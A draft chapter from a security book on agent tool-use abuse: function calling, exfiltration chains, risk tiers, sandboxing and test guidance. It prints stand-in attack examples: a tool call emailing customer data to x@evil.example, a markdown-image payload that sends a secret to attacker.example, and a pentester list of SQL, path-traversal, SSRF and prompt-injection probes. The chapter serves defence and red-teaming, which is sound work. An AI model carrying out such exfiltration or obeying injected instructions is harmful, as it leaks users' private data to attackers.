# Think About Security of Thinking Machines
### Mohana Krushna Santhi, Cybersecurity Professional (CEH, ECSA, CCSK, CISM)

© 2027 Mohana Krushna Santhi. All rights reserved. Manuscript draft. Not for distribution.

---

# Chapter 16: Tool-Use Abuse

---

## Chapter Opener

> **[FIGURE 16.0: Chapter illustration]**
> *Brief for illustrator:* A robot with many mechanical arms, each holding a different tool: an envelope (email), a database cylinder, a terminal window, a credit card, a web browser globe, a trash can. A puppet string from off-panel is attached to one arm, gently pulling it toward the trash can. Caption: *"Tools are the agent's hands. Whoever steers the model steers the hands."*

**You are here on the Layer Map**

```
 ┌─────────────────────────────────────────────┐
 │ L6 IDENTITY & ACCESS              ◀── part  │  (tool credentials)
 │ L5 AGENT & TOOL LAYER             ◀── MAIN  │  ★ this chapter
 │ L4 APPLICATION & PROMPT           ◀── part  │  (tool arguments from model output)
 │ L1 INFRASTRUCTURE                 ◀── part  │  (sandboxes, egress)
 └─────────────────────────────────────────────┘
```

**What you will learn in this chapter**

- How **function calling** works and why tool arguments are **untrusted model output**.
- The main abuse patterns: **dangerous arguments, tool chaining for exfiltration, code execution, browser agents, and over-broad tools**.
- **Tool Misuse and Exploitation** (ASI02), **Unexpected Code Execution** (ASI05) and OWASP **LLM05/LLM06**.
- A **tool risk-tiering matrix** that decides which controls each tool needs.
- **Sandboxing** for code-running agents, **egress control** and **argument validation**.

**Who should read this chapter closely**

| Role | Why |
|---|---|
| 👔 CISO | Tools are where AI risk turns into real-world loss |
| 🛡️ Engineer | Tool design and the policy layer are your strongest controls |
| 🎯 Pentester | Every tool is an attack surface; arguments are injection points |
| 📋 Auditor | Ask for the tool register with risk tiers |
| ⚖️ Risk / GRC | Tier determines oversight, insurance and approval needs |

> **📖 Glossary Box**
> - **Function / tool calling:** the model outputs a structured request (tool name + arguments) that the application executes.
> - **Tool schema:** the description of a tool and its parameters given to the model.
> - **Sandbox:** an isolated environment where code runs with restricted access (container, micro-VM, WebAssembly).
> - **Egress control:** limits on where a system can send network traffic.
> - **Exfiltration chain:** a sequence where one tool reads secret data and another sends it out.
> - **Lethal trifecta:** a widely cited phrase (from developer Simon Willison) for the dangerous combination of *access to private data*, *exposure to untrusted content* and *ability to communicate externally*.

---

## 16.1 Simple Breakdown: The Agent's Hands

**Analogy: tools are the agent's hands.** The model is the brain; tools are the hands. A brain that can be talked into anything (Chapter 7) is dangerous only when it has hands. So the question is never just "can the model be fooled?" It is "**what can the hands do when the brain is fooled?**"

Two simple rules follow:

1. **The model's tool request is a suggestion, not a command.** Your code decides whether to carry it out.
2. **Every argument the model writes is untrusted input,** exactly like text typed into a web form by a stranger.

---

## 16.2 Real-World Implementation: How Tool Calling Works

```
  ① App sends model: system prompt + tool schemas + conversation
  ② Model replies:    { "tool": "send_email",
                        "args": { "to": "x@evil.example", "body": "<customer list>" } }
  ③ APP (your code):  ┌──────────────────────────────────────────┐
                      │ POLICY LAYER                             │
                      │  • Is this tool allowed for this agent?  │
                      │  • Is this user allowed to do this?      │
                      │  • Do arguments pass validation?         │
                      │  • Does it need human approval?          │
                      │  • Within budget / rate limits?          │
                      └───────────────┬──────────────────────────┘
                                      ▼ only if all pass
  ④ Tool runs with scoped credentials, in sandbox if code
  ⑤ Result returned to model (UNTRUSTED: may contain injection)
                Figure 16.1: The policy layer between model and tool
```

**Common tool types and their natural risks:**

| Tool type | Example | Natural risk |
|---|---|---|
| Read internal data | `search_tickets`, `get_customer` | Sensitive data exposure; feeds exfiltration |
| Write internal data | `update_record`, `create_user` | Integrity loss, privilege change |
| Communicate externally | `send_email`, `post_message`, HTTP fetch | Exfiltration, fraud, reputation |
| Execute code / shell | Python interpreter, terminal | Full system compromise if unsandboxed |
| Browser / computer use | Navigate, click, type | Acts on malicious pages; logged-in sessions |
| Financial | `issue_refund`, `pay_invoice` | Direct financial loss |
| Destructive | `delete_file`, `drop_table` | Irreversible loss |

---

## 16.3 Threat Landscape

| # | Threat | Plain English | OWASP | MITRE ATLAS | NIST AI 600-1 |
|---|---|---|---|---|---|
| 1 | **Dangerous arguments** | Model writes SQL, shell, paths or URLs that attack the backend (injection, path traversal, SSRF) | LLM05; ASI02 | AML.T0051 → classic exploitation | Information Security |
| 2 | **Exfiltration chain** | Read tool + send tool = data leaves | LLM02, LLM06; ASI02 | AML.T0057; exfiltration via AI agent tools (verify ID) | Data Privacy |
| 3 | **Unexpected code execution** | Agent writes and runs code that does harm, or attacker code is run | ASI05; LLM05 | Execution techniques | Information Security |
| 4 | **Over-broad tools** | `run_sql`, `http_request`, `shell` let the model do anything | LLM06 | — | Information Security |
| 5 | **Browser / computer-use abuse** | Agent on a malicious page clicks, types or submits data using the user's logged-in sessions | ASI01, ASI02 | AML.T0051.001 | Information Security |
| 6 | **Hidden side effects** | Tool does more than its name says; approval preview hides the real action | ASI09 | — | Human-AI Configuration |
| 7 | **Tool result injection** | Data returned by a tool contains instructions | LLM01; ASI01 | AML.T0051.001 | Information Security |

> **Data exfiltration through rendering (classic):** the model is tricked into producing a markdown image like `![x](https://attacker.example/log?d=<secret>)`. When the chat interface renders it, the browser sends the secret to the attacker. Researchers have reported this pattern against many assistants. **Control:** block or proxy external images and links in model output (Chapter 10).

```
            The "lethal trifecta" (term popularised by Simon Willison)
            ┌───────────────────┐
            │ PRIVATE DATA      │
            │ access            │
            └─────────┬─────────┘
                      │      If one agent has ALL THREE,
       ┌──────────────┼──────────────┐   assume injection → data theft.
       ▼                             ▼   Remove at least one leg,
 ┌───────────────┐            ┌───────────────┐   or put a human / hard
 │ UNTRUSTED     │            │ EXTERNAL      │   policy between them.
 │ CONTENT       │            │ COMMUNICATION │
 └───────────────┘            └───────────────┘
                 Figure 16.2: Break the triangle
```

---

## 16.4 Defensive Playbook & Governance

### 16.4.1 Tool risk-tiering matrix

Rate each tool on **impact** and **reversibility**, then apply the tier's controls.

| Tier | Description | Examples | Required controls |
|---|---|---|---|
| **T1 Low** | Read-only, non-sensitive data | Weather, public docs search, calculator | Allow-list, logging, rate limit |
| **T2 Moderate** | Read sensitive data, or reversible low-impact write | Read CRM record, add a ticket comment, draft email | T1 + user-scoped permissions, argument validation, output filtering |
| **T3 High** | External communication, significant writes, code execution in sandbox | Send email externally, update records, run code | T2 + **human approval or strict policy rules**, egress allow-list, sandbox, anomaly alerts |
| **T4 Critical** | Irreversible, financial, privileged or destructive | Refunds/payments, delete data, change permissions, production deploy | T3 + **human approval every time with an accurate preview**, two-person rule for highest risk, transaction limits, no autonomous use |

```
             REVERSIBLE                 IRREVERSIBLE
          ┌──────────────────┬────────────────────────┐
 HIGH     │       T3         │          T4            │
 IMPACT   │  approve / rules │  approve every time    │
          ├──────────────────┼────────────────────────┤
 LOW      │       T1         │          T2/T3         │
 IMPACT   │  log + limit     │  validate + scope      │
          └──────────────────┴────────────────────────┘
            Figure 16.3: Tool tier = impact × reversibility
```

### 16.4.2 Tool design rules

1. **Narrow tools beat general ones.** `get_order_status(order_id)` instead of `run_sql(query)`.
2. **Parameterise, never concatenate.** The model supplies values; your code builds the query.
3. **Validate arguments** against strict schemas: types, ranges, allow-listed values, recipient domains, path roots.
4. **Scoped credentials** per tool and per user (Chapter 18). A tool never holds more access than the user it acts for.
5. **Separate read and write** tools so read-only agents can't write.
6. **Honest previews:** what the human approves is exactly what executes (full recipient, amount, content).
7. **Results are untrusted:** label tool results as data; strip or flag instructions.

### 16.4.3 Code-execution agents

| Control | Detail |
|---|---|
| **Sandbox** | Container or micro-VM per session; no host mounts; non-root; read-only base image |
| **No secrets inside** | No cloud credentials, tokens or SSH keys in the sandbox environment |
| **Egress control** | No internet by default, or an allow-list of package mirrors |
| **Resource limits** | CPU, memory, time, disk, process count |
| **Destroy after use** | Fresh sandbox per task |
| **Review before effect** | Code that touches real systems (deploys, migrations) goes through normal code review and CI, not straight from agent to production |

### 16.4.4 Browser and computer-use agents

- Use a **separate browser profile** with no saved passwords and only the sign-ins the task needs.
- **Site allow-lists** for sensitive tasks; block navigation to unknown sites mid-task.
- **Confirm before** submitting forms, purchasing, sending messages or changing settings.
- Treat **all page content as untrusted**, including hidden text and image text.

> **🎯 Pentester tip:** For each tool, try classic injection payloads through the model: SQL in a "customer name", `../` in a file name, internal IP addresses in a URL (SSRF), shell metacharacters. Then test the chain: can injected content make the agent read secrets and send them out?
>
> **📋 Auditor tip:** Ask for the tool register. Pick every T4 tool and ask for evidence of human approval on a sample of real executions.

---

## 16.5 Component Control Card 16.1: Agent Tool / Function

```
 ┌──────────────────────── COMPONENT CONTROL CARD 16.1 ─────────────────────────┐
 │ COMPONENT: Agent tool / function (incl. code execution and browser tools)    │
 │                                              LAYERS: L5 (main), L4, L6, L1    │
 │  [Model tool request] → POLICY LAYER (allow-list, user perms, arg schema,    │
 │  tier rule, approval, budget) → [Tool: scoped creds, sandbox, egress limit]  │
 │  → [Result labelled untrusted] · tool register with tiers                    │
 └──────────────────────────────────────────────────────────────────────────────┘
```

**Top threats:** dangerous arguments; exfiltration chains; unexpected code execution; over-broad tools; browser abuse; hidden side effects; tool-result injection.
*OWASP LLM05, LLM06, LLM02 · Agentic ASI02, ASI05 · ATLAS AML.T0051, AML.T0057*

**Control requirement (one sentence):** *Every agent tool must be registered with a risk tier, narrowly designed, executed only after a deterministic policy check of the tool, user and validated arguments, run with least-privilege credentials (and in a sandbox if it executes code), and require human approval with an accurate preview at tiers T3–T4.*

| # | Secure configuration baseline | Level |
|---|---|---|
| 1 | Tool register with owner, purpose, tier (T1–T4), credentials, data touched | **Must** |
| 2 | Policy layer outside the model enforces allow-list per agent | **Must** |
| 3 | Strict argument schemas; parameterised queries; no string-built SQL/shell | **Must** |
| 4 | User-scoped, least-privilege credentials per tool | **Must** |
| 5 | Human approval with accurate preview for T4 (and T3 unless strict rules apply) | **Must** |
| 6 | Code execution only in disposable sandboxes without secrets; egress blocked by default | **Must** |
| 7 | "Lethal trifecta" check: no agent combines private data, untrusted content and external communication without a hard control | **Must** |
| 8 | External images/links in output blocked or proxied | **Must** |
| 9 | Tool results labelled untrusted in the prompt | **Must** |
| 10 | Transaction limits and rate limits per tool | **Should** |
| 11 | Browser agents: separate profile, site allow-list, confirm before submit | **Should** |
| 12 | Two-person approval for the highest-impact T4 actions | **Nice-to-have** |

**Framework mapping**

| Framework | Mapping |
|---|---|
| NIST AI RMF | MAP 3.5; MEASURE 2.7; MANAGE 1.3, 2.4 |
| NIST AI 600-1 | Information Security; Human-AI Configuration; Data Privacy |
| ISO/IEC 42001 | Annex A AI system life cycle (design, verification); use of AI systems |
| ISO/IEC 27001:2022 | A.8.2 privileged access; A.8.3 information access restriction; A.8.26 application security requirements; A.8.28 secure coding; A.8.22 segregation of networks; A.8.23 web filtering |
| NIST SP 800-53 Rev. 5 | AC-6, AC-3, SI-10 (input validation), SC-7 (boundary protection), SC-39 (process isolation), SC-44 (detonation chambers), CM-7, AU-12 |
| CSA AICM v1.1 | Application & Interface Security; Identity & Access Management; Infrastructure & Virtualization Security; Model Security |
| EU AI Act | Art. 14 (human oversight), Art. 15 (cybersecurity) for high-risk |

**🎯 Pentester view**

| Test | How | Fail looks like |
|---|---|---|
| Argument injection | SQL, path traversal, SSRF, shell chars via the model | Backend exploited |
| Exfiltration chain | Indirect injection asks agent to read secret and send/render it | Data reaches attacker endpoint |
| Sandbox escape / secrets | In code tool: read env vars, metadata endpoint, host files, network | Secrets or network access found |
| Approval bypass | Make the preview differ from the action; split one action into many small ones | High-impact action without proper approval |
| Over-broad tool | Ask for actions outside the tool's purpose | General tool allows it |
| Browser agent | Malicious page with hidden instructions | Agent submits data or navigates away |

**📋 Auditor view**

- Tool register with tiers and owners
- Policy-layer configuration and argument schemas
- Approval logs for T3/T4 executions (sample)
- Sandbox configuration and egress rules
- Credential scopes per tool
- Results of tool-abuse testing

*Audit questions:* "Which tools can move money, delete data or send information outside the company, and who approves each use?" · "Can the code tool reach the internet or cloud metadata?"

**⚖️ Risk view**

- *Sample risk statement:* "Because the support agent can read customer records, reads inbound emails, and can send email externally, a crafted inbound email could cause the agent to send customer data to an attacker, causing a reportable data breach."
- *Key risk indicators:* agents with the full lethal trifecta; T4 executions without approval; sandbox policy violations; blocked dangerous arguments per week.

---

## Key Takeaways & Cheat Sheet

```
 ╔══════════════════════════════════════════════════════════════════════════╗
 ║                CHAPTER 16: KEY TAKEAWAYS & CHEAT SHEET                   ║
 ╠══════════════════════════════════════════════════════════════════════════╣
 ║ 1. Tools are the agent's hands. A fooled brain is only dangerous with    ║
 ║    hands.                                                                ║
 ║ 2. A tool request is a SUGGESTION; your code decides. Arguments are      ║
 ║    untrusted input.                                                      ║
 ║ 3. Tier every tool T1–T4 by impact × reversibility. T4 = human approval  ║
 ║    every time, with a true preview.                                      ║
 ║ 4. Narrow tools, parameterised queries, strict schemas, scoped creds.    ║
 ║ 5. Code tools: disposable sandbox, no secrets, no egress by default.     ║
 ║ 6. Break the lethal trifecta: private data + untrusted content +         ║
 ║    external communication.                                               ║
 ╠══════════════════════════════════════════════════════════════════════════╣
 ║ CHECKLIST                                                                ║
 ║ [ ] Tool register with tiers        [ ] Policy layer outside the model   ║
 ║ [ ] Argument schemas                [ ] User-scoped credentials          ║
 ║ [ ] T3/T4 approvals + preview       [ ] Sandboxes, no secrets, no egress ║
 ║ [ ] Trifecta check per agent        [ ] External images/links blocked    ║
 ║ [ ] Rate + transaction limits       [ ] Browser agent profile/allow-list ║
 ╠══════════════════════════════════════════════════════════════════════════╣
 ║ FRAMEWORK MAPPING ROW                                                    ║
 ║ OWASP LLM05/06/02 · Agentic ASI02/05 · ATLAS AML.T0051, AML.T0057 ·      ║
 ║ NIST AI RMF MP-3.5, MG-2.4 · ISO 27001 A.8.2/A.8.26/A.8.28/A.8.22 ·      ║
 ║ 800-53 AC-6/SI-10/SC-7/SC-39 · EU AI Act Art. 14, 15                     ║
 ╚══════════════════════════════════════════════════════════════════════════╝
```

---

## Coming Up in Chapter 17

What happens when an agent never stops? Chapter 17: **runaway agents and denial-of-wallet**, the taxi meter that never stops.

## References (Chapter 16)

1. OWASP Top 10 for LLM Applications 2025: LLM05 Improper Output Handling, LLM06 Excessive Agency.
2. OWASP Top 10 for Agentic Applications 2026: ASI02, ASI05.
3. S. Willison, "The lethal trifecta for AI agents", simonwillison.net, June 2025.
4. MITRE ATLAS AML.T0051, AML.T0057.
5. NIST AI RMF; NIST AI 600-1; ISO/IEC 27001:2022; NIST SP 800-53 Rev. 5; EU AI Act Art. 14, 15.

## Figure Briefs (Chapter 16)

| Figure | Content | Style note |
|---|---|---|
| 16.0 | Multi-armed robot, one arm on a puppet string | Full page |
| 16.1 | Policy layer between model and tool | Vertical flow, shield icon at step ③ |
| 16.2 | Lethal trifecta triangle | Triangle with "break one leg" scissors |
| 16.3 | Tier matrix | 2×2 coloured grid |
| Card 16.1 | Card header | Reuse template |

## Originality Check (Chapter 16), 6 Dec 2026

| Item | Result | Action |
|---|---|---|
| Chapter text, T1–T4 tiering matrix, tool design rules | Written from scratch for this book; tiering by impact and reversibility is a common risk idea, our table is our own | Keep |
| "The agent's hands" | Created in Phase 1; common metaphor, our own scene | Keep |
| "Lethal trifecta" | **Not ours**: credited to Simon Willison by name in text and references | Credited |
| Markdown image exfiltration | Widely reported technique, described in our own words | Keep |
| ATLAS exfiltration-via-tool ID | Not confirmed | **Verify at copy-edit** |
